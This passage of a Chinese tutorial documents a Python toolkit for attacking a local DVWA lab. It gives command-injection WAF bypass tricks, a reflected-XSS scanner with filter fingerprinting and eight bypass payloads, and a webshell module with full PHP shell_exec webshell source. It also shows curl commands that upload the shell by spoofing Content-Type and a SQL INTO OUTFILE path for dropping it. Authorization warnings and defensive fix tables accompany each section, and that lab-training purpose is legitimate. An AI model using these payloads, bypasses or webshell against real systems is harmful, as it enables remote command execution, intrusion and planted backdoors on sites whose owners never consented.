2. PHPSESSID 过期（换新的 cookie）
3. 级别是 impossible（换 `-l low`）

### 13.3 真有 WAF 时会被什么规则拦住

| WAF 规则关注的 | 例子 |
| --- | --- |
| 命令分隔符 | `;` `&&` `\|\|` `\|` `` ` `` `$(` |
| 命令关键字 | `whoami` `id` `cat` `ls` `ping` `cmd.exe` `powershell` `bash` |
| 目录/文件特征 | `/etc/passwd` `win.ini` `..\..\` |
| 编码异常 | 双重 URL 编码、`%00`、混合大小写、Unicode 变体 |

对应的绕过方向（**仅限你自有授权的实验环境**）：

| 思路 | 具体做法 | 限制 |
| --- | --- | --- |
| 换分隔符 | `&` 被拦就试 `\|`、换行 `%0a` | high 级别只剩 `\|` |
| cmd 转义符 | `who^ami`（cmd 的 `^` 会吃掉自身） | 仅 Windows cmd |
| 引号拆分 | `wh"o"ami` | 仅 Windows cmd |
| 变量拼接 | `set a=who&&call %a%ami` | 含 `&`，high 不可用 |
| 编码执行 | `powershell -enc <base64>` | 含 `-`，high 会被删 |
| 换注入点 | 把 payload 放到 User-Agent / 别的参数里 | 取决于服务端是否拼接 |

这些技巧只在**你拥有或已获授权**的目标上使用。DVWA 的 impossible 级别之所以防得住，恰恰是因为它用了**输入白名单**（四段纯数字）而不是黑名单 —— 黑名单永远在补洞的路上。

### 13.4 真正有效的防御

| 措施 | 说明 |
| --- | --- |
| 输入白名单 | 只接受合法 IP / 域名，其余直接拒绝（DVWA impossible 的做法） |
| `escapeshellarg()` | 拼接前对每个参数做 shell 转义 |
| 禁用危险函数 | `disable_functions = shell_exec,exec,system,passthru,popen` |
| 最小权限 | PHP 以低权限账号运行，别用 `nt authority\system` |
| WAF | 只是补丁，不是根治；能拦已知特征，拦不住变体 |

## 14. 反射型 XSS（xss）

第四个工具，攻击面换成 `/vulnerabilities/xss_r/`，其余全部复用。

```
sqli_tool/xss.py              # 命令行入口
sqli_tool/run_xss.bat         # 双击运行
sqli_tool/poc_xss_alert.py    # 独立 PoC：弹窗 alert('haha')（仅标准库）
sqli_tool/sqlitool/xss.py     # 引擎：探针矩阵、反射分析、PoC URL 生成
```

### 14.1 协议来自实际源码（`vulnerabilities/xss_r/source/*.php`）

中文版 DVWA 的回显模板是 `<pre>你好 {name}</pre>`：

| 级别 | 过滤逻辑 | 能绕过吗 |
| --- | --- | --- |
| low | 直接 `echo`，无过滤 | 任意 payload |
| medium | `str_replace('<script>', '', $name)` —— **大小写敏感**，且只删一次 | `<ScRiPt>` / `<scr<script>ipt>` |
| high | `preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $name)` | 换成不含 s-c-r-i-p-t 序列的标签：`<svg onload>`、`<img onerror>` |
| impossible | `htmlspecialchars()` + 校验 CSRF token | 不可注入 |

三个可注入级别都会发 `X-XSS-Protection: 0`（DVWA 故意关掉浏览器自带防护，方便演示）。

### 14.2 判定标准

**原样反射 = 会执行。** 工具不去跑浏览器，只判断一件事：

> payload 的字节序列是否**一字不差**地出现在响应体里。

因为回显位置是 `<pre>你好 ...</pre>`，属于 HTML 文本上下文，只要 `<`、`>`、事件属性没被转义或删除，浏览器解析到这里就会执行。工具同时记录三种情况：

| 判定 | 含义 |
| --- | --- |
| `executable` | payload 原样反射 → 浏览器打开就弹窗 |
| `encoded` | 被 `htmlspecialchars` 转成 `&lt;svg...` → 不执行 |
| `partial` | `alert('haha')` 还在，但标签被删了 → 无法自动触发 |
| `filtered` | 参数被处理过，payload 没完整回来 |
| `no_reflection` | 参数没反射（未登录 / 级别 impossible / 参数名不对） |

> 想 100% 确认弹窗，只能用浏览器或 headless 浏览器。所以工具命中后直接给你一条**可粘贴进浏览器验证的 URL**，比任何静态判断都可靠。

### 14.3 内置 8 条 payload（现作为兜底清单）

> 现在的默认行为是 **先分析过滤规则再自动生成**（见 14.10）。下面这 8 条是生成的兜底集合，
> 用 `--list-payloads` 也能单独查看。

全部只调用 `alert('haha')`，不改页面、不读 cookie、不发外部请求（只有 `<img src=x>` 会让浏览器多请求一次 `/x` 并得到 404）。

| # | payload | low | medium | high | 说明 |
| --- | --- | --- | --- | --- | --- |
| 1 | `<script>alert('haha')</script>` | ✅ | ❌ | ❌ | 最直接，无附加请求 |
| 2 | `<svg onload=alert('haha')>` | ✅ | ✅ | ✅ | **万能**，不含 s-c-r-i-p-t 序列 |
| 3 | `<details open ontoggle=alert('haha')>` | ✅ | ✅ | ✅ | 冷门事件，绕事件黑名单 |
| 4 | `<ScRiPt>alert('haha')</ScRiPt>` | ✅ | ✅ | ❌ | 绕 medium 的大小写敏感替换 |
| 5 | `<scr<script>ipt>alert('haha')</script>` | ✅ | ✅ | ❌ | 绕 medium 的「只删一次」 |
| 6 | `<svg/onload=alert('haha')>` | ✅ | ✅ | ✅ | 无空格写法，绕按空格切词的 WAF |
| 7 | `<img src=x onerror="alert('haha')">` | ✅ | ✅ | ✅ | 多一次 `/x` 404 |
| 8 | `<img src=x onerror="&#97;lert('haha')">` | ✅ | ✅ | ✅ | HTML 实体，绕 `alert(` 关键字匹配 |

按「副作用最小 → 最可能成功」排序，命中第一条即作为 PoC 建议。

### 14.4 用法

```powershell
# 推荐：会话失效时自动登录，不依赖手工复制的 PHPSESSID
.\.venv\Scripts\python.exe xss.py --auto-login -l all

# 默认：先分析过滤规则，再按规则自动生成 payload
.\.venv\Scripts\python.exe xss.py

# 三个级别全测，最后汇总
.\.venv\Scripts\python.exe xss.py -l all

# 只分析过滤规则，不试射 payload
.\.venv\Scripts\python.exe xss.py --fingerprint

# 只用自己的 payload（-p 可重复，会跳过自动生成）
.\.venv\Scripts\python.exe xss.py -p "<svg onload=alert('haha')>"

# 看内置 payload 清单
.\.venv\Scripts\python.exe xss.py --list-payloads

# 详细模式，打印反射上下文
.\.venv\Scripts\python.exe xss.py -v --json xss.json
```

| 参数 | 默认 | 说明 |
| --- | --- | --- |
| `-t, --target` | `http://127.0.0.1/vulnerabilities/xss_r/` | 目标地址 |
| `-c, --cookie` | `PHPSESSID=m2rf5dqfh939jj93nts9a96fi0` | 与其它三个工具同一套 cookie |
| `-l, --level` | `low` | `low` / `medium` / `high` / `all` |
| `-p, --payload` | 自动生成 | 自定义 payload，可重复；给了就不自动生成 |
| `--auto-login` | 关 | cookie 失效时用用户名密码自动登录（**推荐**，免去手工取 PHPSESSID） |
| `--user` / `--password` | `admin` / `password` | 自动登录用的账号 |
| `--fingerprint` | | 只输出过滤规则画像，不试射 |
| `--delay` / `--timeout` | 0 / 20 | 请求间隔与超时 |
| `--list-payloads` | | 列出内置 payload |
| `--json` | 无 | 结果写入 JSON |
| `--no-color` / `-v` | | 关彩色 / 打印反射上下文 |

退出码：`0` 可弹窗，`1` 不可执行，`2` 登录态问题，`3` 网络/目标异常。

### 14.5 输出样例

```
[low] 反射检测
  [+] 可执行    script       payload 原样反射，浏览器打开即弹窗
  [+] 可执行    svg          payload 原样反射，浏览器打开即弹窗
  ...

[medium] 反射检测
  [!] 被过滤    script       参数被处理过，payload 没有完整反射回来
  [+] 可执行    svg          payload 原样反射，浏览器打开即弹窗
  ...

[high] 反射检测
  [!] 被过滤    script-nest  参数被处理过，payload 没有完整反射回来
  [+] 可执行    svg          payload 原样反射，浏览器打开即弹窗
  ...

==============================================================
  汇总
==============================================================
  级别    可弹窗  结论        请求  耗时
  low     是      executable  3     0.09s
  medium  是      executable  9     0.27s
  high    是      executable  16    0.48s

==============================================================
  可直接打开验证的 URL
==============================================================
  [low] http://127.0.0.1/vulnerabilities/xss_r/?name=%3Csvg%20onload%3Dalert%28%27haha%27%29%3E
  [medium] ...
  [high] ...
[!] 浏览器里 DVWA 的 security 需与对应级别一致，否则弹不出来
```

### 14.6 独立 PoC

`poc_xss_alert.py` 只用标准库，自带**探针矩阵**，失败时给出结论：

```powershell
cd C:\phpstudy_pro\WWW\sqli_tool
.\.venv\Scripts\python.exe poc_xss_alert.py            # 或系统 python
.\.venv\Scripts\python.exe poc_xss_alert.py -l high
.\.venv\Scripts\python.exe poc_xss_alert.py --dry-run   # 只打印 URL
```

成功时的输出就是最终交付物：

```
[+] PoC 成功：下面这个 URL 在浏览器里会弹出 alert('haha')
====================================================================
  payload : <svg onload=alert('haha')>
  形态    : svg（不依赖 script 标签，三级别通吃）
  URL     : http://127.0.0.1/vulnerabilities/xss_r/?name=%3Csvg%20onload%3Dalert%28%27haha%27%29%3E

  验证方法：
    1. 浏览器先登录 DVWA，确认右下角 security 是 low
    2. 地址栏粘贴上面的 URL 回车
    3. 应看到标题为「127.0.0.1 显示」的弹窗，内容 haha
====================================================================
```

### 14.7 防火墙绕过分析

WAF 在 XSS 上关注的不是「语法」，而是**特征字符串**：

| 规则关注点 | 典型匹配 |
| --- | --- |
| 标签名 | `<script`、`<iframe`、`<svg`、`<body` |
| 事件属性 | `onerror=`、`onload=`、`onmouseover=`、`onfocus=` |
| JS 函数 | `alert(`、`prompt(`、`confirm(`、`eval(`、`document.cookie` |
| 伪协议 | `javascript:` |
| 编码异常 | `%00`、双重 URL 编码、`\u003c`、`&lt;` 回绕 |

判别方法是**探针矩阵**（PoC 已内置）：用无害字符串分别探，看哪一层在教育你。

| 探针 | 目的 | 结论指向 |
| --- | --- | --- |
| `DSHBASE123` | 反射点是否存在 | 不反射 → 参数名/登录态/级别问题 |
| `<b>DSH</b>` | `<` `>` 是否放行 | 403 → 字符级 WAF；变成 `&lt;b&gt;` → 输出编码 |
| `"DSH'` | 引号是否编码 | 编码 → 属性上下文注入受限 |
| `<script>DSH</script>` | script 关键字 | `<b>` 过而它不过 → **关键字黑名单**（DVWA medium/high 就是这种） |
| `<b onmouseover=DSH>` | 事件属性 | 事件被删 → 事件黑名单 |

四种典型结论：

1. **探针全过、payload 全过** → 无防护，直接弹窗
2. **`<b>` 过、`<script>` 不过** → 关键字黑名单（不是防火墙）→ 换标签：`<svg onload>`、`<img onerror>`、`<details ontoggle>`
3. **`<b>` 直接 403** → WAF 字符级拦截 → 换标签/换事件已无用，考虑实体编码、大小写、`<svg/onload>` 无空格
4. **内容回来了但变成 `&lt;b&gt;`** → 输出编码（`htmlspecialchars`）→ 防护到位，这是唯一「不是绕过题」的情况

绕过方向对照表：

| 思路 | 例子 | 针对的防护 |
| --- | --- | --- |
| 换标签 | `<svg onload=...>`、`<img onerror=...>`、`<details ontoggle=...>` | `script` 关键字黑名单 |
| 大小写混写 | `<ScRiPt>` | 大小写敏感的替换 |
| 嵌套还原 | `<scr<script>ipt>` | 只做一次 `str_replace` 的过滤 |
| 去掉空格 | `<svg/onload=...>` | 按空格切词的正则 |
| HTML 实体 | `onerror="&#97;lert('haha')"` | `alert(` 关键字匹配 |
| 冷门事件 | `ontoggle`、`onfocus`、`onanimationstart` | 事件白名单 |
| JS 转义 | `<script>\u0061lert('haha')</script>` | `alert` 关键字（仅在 `<script>` 内有效，属性里不生效） |

> 以上是「目标有 WAF 时怎么判、怎么换」的分析思路。你本机这套 DVWA **没有 WAF**：
> low 无过滤、medium/high 是 DVWA 自己的黑名单、impossible 是输出编码。
> 所以本地测出的「被过滤」不等于被防火墙拦，看 `poc_xss_alert.py` 的探针矩阵结论即可区分。

### 14.8 防御视角

| 措施 | 说明 |
| --- | --- |
| 输出编码 | `htmlspecialchars($s, ENT_QUOTES, 'UTF-8')` —— XSS 防御的唯一正解，按输出上下文编码 |
| CSP | `Content-Security-Policy: script-src 'self'` —— 即使注入成功也执行不了 |
| HttpOnly | cookie 加 HttpOnly，注入成功也偷不到会话 |
| 输入校验 | 能用白名单就用白名单 |
| `X-XSS-Protection` | **别学 DVWA 的 `0`**，那行是为了演示故意关掉浏览器防护的 |

黑名单（medium/high 那种）永远在补洞：`<script>` 被拦还有 `<svg>`，`alert` 被拦还有实体编码。

### 14.9 与另外三个工具的集成点

| 复用项 | 说明 |
| --- | --- |
| cookie 解析 | 同一个 `client.parse_cookie_string()` |
| 难度控制 | 同一个 `security=<level>` cookie |
| 会话失效处理 | 跳 `login.php` 时统一报「会话已失效」，提示换 PHPSESSID |
| 输出风格 | 同一个 `Console` |
| 批量级别 | 同一个 `--level all` 机制，最后统一汇总 |
| Web 控制台 | 顶部切到 `XSS REFLECT`，STATS 换成 verdict / payload / requests，右侧变成 `reflection` 表格（逐条 payload + 判定），命中后出现可点击的 PoC URL |

### 14.10 过滤规则分析 → 自动绕过（核心功能）

程序不再硬编码"猜"哪些 payload 能用，而是**先在目标上把规则测出来，再按规则造 payload**。整个过程两阶段：

```
阶段一  fingerprint_filter()   在目标上打 30 来个探针，得出规则画像
阶段二  build_payloads()       按画像排列组合，生成能过的 payload
```

#### 阶段一：探针怎么判

每个探针都带一个随机标记（`DSH` + 8 位十六进制），用「结构是否还在 + 标记是否还在」三态判断：

| 观察 | 结论 |
| --- | --- |
| 结构在、标记在 | **放行** |
| 结构没了、标记还在 | **被删**（黑名单过滤） |
| 结构在、标记变成 `&lt;` | **被转义**（输出编码，不可注入） |
| 结构没了、标记也没了 | 整段被拦（WAF / 正则吞掉） |

探测项：

| 类别 | 探针 | 得到什么 |
| --- | --- | --- |
| 基线 | `DSH1234ABCD` | 参数是否反射 |
| 转义 | `<b>标记</b>`、`标记"标记'` | 尖括号、引号是否编码 |
| 标签 ×12 | `<script>标记</script>`、`<svg data-dsh=标记>` … | 哪些标签能过 |
| 事件 ×7 | `<b onload=data-标记>` … | 哪些事件能过 |
| 关键字 ×4 | `标记alert标记`、`标记javascript:标记` … | 哪些关键字被拦 |
| 大小写 | `<script>` vs `<ScRiPt>` | 过滤是否区分大小写 |
| 单次替换 | `<scr<script>ipt>` 是否还原成 `<script>` | 能否嵌套绕过 |
| 空格 | `<svg onload=x>` vs `<svg/onload=x>` | 是否按空格切词 |

> 标签探测必须用带标记的属性（`<svg data-dsh=标记>`），不能只搜 `<img`：页面本身就有 `<img>`、`<input>`、`<a>`，只搜标签名会全部误判为放行。

#### 阶段二：按画像生成绕过

```
放行 script        → <script>alert('haha')</script>
区分大小写         → <ScRiPt>alert('haha')</ScRiPt>
只替换一次         → <scr<script>ipt>alert('haha')</script>
script 被拦        → <svg onload=...> / <details open ontoggle=...> / <body onload=...>
空格敏感           → <svg/onload=alert('haha')>
alert 关键字被拦    → 属性里用 &#97;lert('haha')，script 里用 \u0061lert('haha')
全都不行           → 补上内置 8 条兜底
```

生成的 payload 列表顺序 = 最可能成功在前，命中第一条即作为 PoC 建议。

#### 三个级别会得到什么画像（按源码推导）

| 画像项 | low | medium | high |
| --- | --- | --- | --- |
| 反射 | 是 | 是 | 是 |
| 尖括号转义 | 否 | 否 | 否 |
| 放行标签 | 全部 | 除 script 外全部 | 除 script 外全部 |
| 区分大小写 | 否 | **是** | 否 |
| 只替换一次 | 否 | **是** | 否 |
| 空格敏感 | 否 | 否 | 否 |
| 自动生成的绕过 | `<script>` | `<ScRiPt>` / `<scr<script>ipt>` | `<svg onload>` |

high 那行看着和 medium 一样，但实际机制完全不同：medium 是「替换 `<script>` 字面量」（所以大小写和嵌套有用），high 是「正则匹配 `<` 后是否按序出现 s-c-r-i-p-t」（所以混写和嵌套都没用，只能换标签）。

#### 用法

```powershell
# 只看规则画像（不试射 payload）
.\.venv\Scripts\python.exe xss.py --fingerprint

# 完整流程：分析规则 + 自动绕过 + 出 PoC
.\.venv\Scripts\python.exe xss.py -l all
```

输出：

```
==============================================================
  过滤规则分析
==============================================================
    反射: 是
    尖括号转义: 否
    引号转义: 否
    放行标签: svg, img, details, body, iframe, math, video, marquee, a, input, select
    过滤标签: script
    放行事件: onload, onerror, ontoggle, onfocus, onstart, onanimationstart, onpointerover
    过滤事件: （无）
    过滤关键字: （无）
    区分大小写: 是
    只替换一次: 是
    空格敏感: 否
    探测请求: 28
[*] 过滤区分大小写 -> 混写标签如 <ScRiPt> 可绕过
[*] 过滤只替换一次 -> <scr<script>ipt> 可还原出 <script>
[*] script 被单独拦截 -> 用不含 s-c-r-i-p-t 序列的标签
```

Web 界面的 `scan summary` 面板也会显示 `allowed tags` / `blocked tags` / `escape angle` / `case sensitive` / `single pass` 这几行。


---

## 15. WebShell 落地与使用

> **适用范围**：仅限本机 DVWA 实验环境（`127.0.0.1`）。webshell 带随机口令、单命令执行、可自毁，
> 不写持久化、不反弹连接、不做批量操作。上线到任何非授权目标都属于违法行为。

### 15.1 三条路径 × 三个级别（结论来自实际源码）

| 投递方式 | low | medium | high | 源码依据 |
| --- | --- | --- | --- | --- |
| **文件上传模块** `/vulnerabilities/upload/` | ✅ | ✅ | ❌ | `medium.php` 只校验 `$_FILES['uploaded']['type']`（客户端可控的 Content-Type）+ 大小 < 100000，**完全不看扩展名**；`high.php` 要求扩展名 ∈ {jpg,jpeg,png} 且 `getimagesize()` 通过 |
| **命令执行写文件** `/vulnerabilities/exec/` | ✅ | ✅ | ❌ | high 会删掉 `( ) $ - ` 反引号，任何含函数调用的 PHP 都会被改坏 |
| **SQL 注入 INTO OUTFILE** | ⚠️ | ⚠️ | ⚠️ | 取决于 `@@secure_file_priv`；phpstudy 的 `my.ini` 未设置该项，MySQL 5.7 默认不放开，多半写不进去 |

**一句话结论**：low / medium 用上传模块一条命令搞定；high 需要先放开 `secure_file_priv` 再走 OUTFILE。

### 15.2 webshell 本体

工具生成的 PHP 只有十几行：

```php
<?php
// DVWA local lab only - minimal webshell
$k = isset($_POST['k']) ? $_POST['k'] : '';
if ($k !== 'DSHxxxxxxxxxxxx') { http_response_code(404); exit; }
if (isset($_POST['d'])) { @unlink(__FILE__); echo 'DSH_DEL'; exit; }
$c = isset($_POST['c']) ? $_POST['c'] : '';
if ($c === '') { echo 'DSH_OK'; exit; }
echo 'DSH_EXEC';
echo shell_exec($c . ' 2>&1');
```

三个设计点：

| 设计 | 原因 |
| --- | --- |
| 口令参数 `k` | 扫描器/路人拿到文件也执行不了（口令错直接 404，看起来就像文件不存在） |
| 空命令返回 `DSH_OK` | 投递后可以无副作用地验证存活 |
| `d=1` 自毁 | 实验结束一条命令删掉自己，不留后门 |

### 15.3 自动化投递

```powershell
cd C:\phpstudy_pro\WWW\sqli_tool

# low：上传模块一条命令，投递 + 验证 + whoami
.\.venv\Scripts\python.exe webshell.py -a deploy -l low -m upload

# medium：同一路径，Content-Type 伪装成 image/jpeg
.\.venv\Scripts\python.exe webshell.py -a deploy -l medium -m upload

# auto：先试上传，失败再试 RCE 写文件
.\.venv\Scripts\python.exe webshell.py -a deploy -l low

# 只用 RCE 路径（指定站点根目录）
.\.venv\Scripts\python.exe webshell.py -a deploy -m rce --web-root "C:\phpstudy_pro\WWW"
```

输出：

```
==============================================================
  路径 1：文件上传模块
==============================================================
[+] 上传成功 -> http://127.0.0.1/hackable/uploads/dsh.php
==============================================================
  验证
==============================================================
[+] webshell 可用: http://127.0.0.1/hackable/uploads/dsh.php
    口令参数: k=DSH3f9a1c7d2e40
    whoami: nt authority\system
```

### 15.4 手工投递（不依赖工具，可直接粘）

**low / medium —— 一条 curl 通吃**（low 会忽略 Content-Type，medium 正好靠它过校验）：

```powershell
# 1. 先写好本地文件
@'
<?php $k=$_POST["k"]??""; if($k!=="TOKEN"){http_response_code(404);exit;}
if(isset($_POST["d"])){@unlink(__FILE__);echo "DSH_DEL";exit;}
$c=$_POST["c"]??""; if($c===""){echo "DSH_OK";exit;}
echo shell_exec($c." 2>&1");
'@ | Set-Content -Encoding UTF8 dsh.php

# 2. 上传（cookie 换成你自己的）
curl.exe -s -b "PHPSESSID=你的SID; security=low" `
  -F "uploaded=@dsh.php;type=image/jpeg" -F "Upload=Upload" `
  http://127.0.0.1/vulnerabilities/upload/

# 3. 验证（应返回 DSH_OK）
curl.exe -s -X POST -d "k=TOKEN" http://127.0.0.1/hackable/uploads/dsh.php

# 4. 执行
curl.exe -s -X POST -d "k=TOKEN&c=whoami" http://127.0.0.1/hackable/uploads/dsh.php
```

需要注意 `Set-Content -Encoding UTF8` 在 PowerShell 5.1 会写入 BOM，PHP 会先输出三个字节。
要么用 `-Encoding ASCII`（纯 ASCII 的 shell 没问题），要么把 BOM 去掉：

```powershell
[IO.File]::WriteAllText("$PWD\dsh.php", $php, (New-Object System.Text.UTF8Encoding($false)))
```

### 15.5 high 级别：SQL 注入 OUTFILE 手工路径

上传和命令执行都被堵死，只剩数据库写文件。**先确认权限**，用 SQL 注入工具执行：

```sql
SELECT @@secure_file_priv, @@datadir, USER()
```

- 返回**空字符串** → 无限制，可以写任意路径 ✅
- 返回某个目录（如 `C:\phpstudy_pro\Extensions\MySQL5.7.26\data\`）→ 只能写那个目录，且该目录不在 web 根下 ❌
- 返回 `NULL` → 完全禁止 ❌

放开限制（仅本机实验）：编辑 `C:\phpstudy_pro\Extensions\MySQL5.7.26\my.ini`，在 `[mysqld]` 下加：

```ini
secure_file_priv=""
```

重启 MySQL 后，用注入点执行（把 PHP 转成十六进制，彻底绕开引号问题）：

```sql
SELECT 0x3c3f70687020246b3d... INTO OUTFILE 'C:/phpstudy_pro/WWW/hackable/uploads/dsh.php'
```

生成十六进制：

```powershell
$php = '<?php ... ?>'
-join ($php.ToCharArray() | ForEach-Object { '{0:x2}' -f [int]$_ })
```

⚠️ `INTO OUTFILE` 的两个限制：目标文件必须**不存在**（用新文件名），且 MySQL 进程要有该目录的写权限。

### 15.6 使用与清理

投递成功后，地址和口令会写进 `webshell_state.json`，**后续不用再手抄 token**：

```powershell
# 执行命令（-x 可重复）
.\.venv\Scripts\python.exe webshell.py -a run -x whoami -x ipconfig

# 一次多条（也可以直接放进 -x 里用分号分隔）
.\.venv\Scripts\python.exe webshell.py -a run -x "ipconfig" -x "tasklist | findstr php"

# 自毁（成功后会自动清掉 webshell_state.json）
.\.venv\Scripts\python.exe webshell.py -a delete

# 三态诊断：文件在/不在/口令错，一眼分清
.\.venv\Scripts\python.exe webshell.py -a probe
```

`-a probe` 的三种结果：

| 输出 | 含义 |
| --- | --- |
| `[+] 文件在，口令正确` | 200 + `DSH_OK` |
| `文件不在（Apache 404）` | Apache 的错误页 → 已删除或从未投递 |
| `文件在但口令不对` | **空白 404** → webshell 自己拒绝了口令 |

> 为什么能区分：口令错时 webshell 主动 `http_response_code(404); exit;`，响应体是空的；
> 文件真没了时是 Apache 的 HTML 错误页。早期版本把这两种 404 混为一谈，
> 会把「口令错」误报成「删除成功」，现已修正。

显式指定（覆盖状态文件里的记录）：

```powershell
.\.venv\Scripts\python.exe webshell.py -a run `
  --url http://127.0.0.1/hackable/uploads/dsh.php --token DSHf68d0c92cd3b `
  -x whoami
```

> 注意：每次 `-a deploy` 都会覆盖同名文件并**换一个新口令**。
> 之前记下的旧 token 立即失效，报错会提示「口令不匹配」——重新 deploy 一次即可。

自毁失败时手工删：

```powershell
Remove-Item C:\phpstudy_pro\WWW\hackable\uploads\dsh.php -Force
Remove-Item C:\phpstudy_pro\WWW\sqli_tool\webshell_state.json -Force
```

**每次实验结束都要确认 `C:\phpstudy_pro\WWW\hackable\uploads\` 是空的**，别把可执行文件留在 web 根下。

### 15.7 防护视角（这个模块存在的意义）

| 漏洞 | 正确的修法 |
| --- | --- |
| 任意文件上传 | 白名单校验扩展名（`pathinfo` 取扩展名后比对）、用 `finfo_file()` 校验真实 MIME、服务端重命名为随机名、存到 web 根之外、上传目录禁止执行 PHP |
| 命令执行 | 不用 `shell_exec`，改用白名单映射或 `escapeshellarg()` + 固定参数；PHP 以低权限账号运行 |
| SQL 写文件 | 应用账号只给 `SELECT/INSERT/UPDATE`，不给 `FILE`；`secure_file_priv` 指向专用目录；`--secure-file-priv` 常开 |
| 纵深 | `open_basedir` 限制 PHP 可访问路径；禁 `shell_exec/exec/system` 等函数；WAF 拦含 `<?php` 的 multipart 上传 |



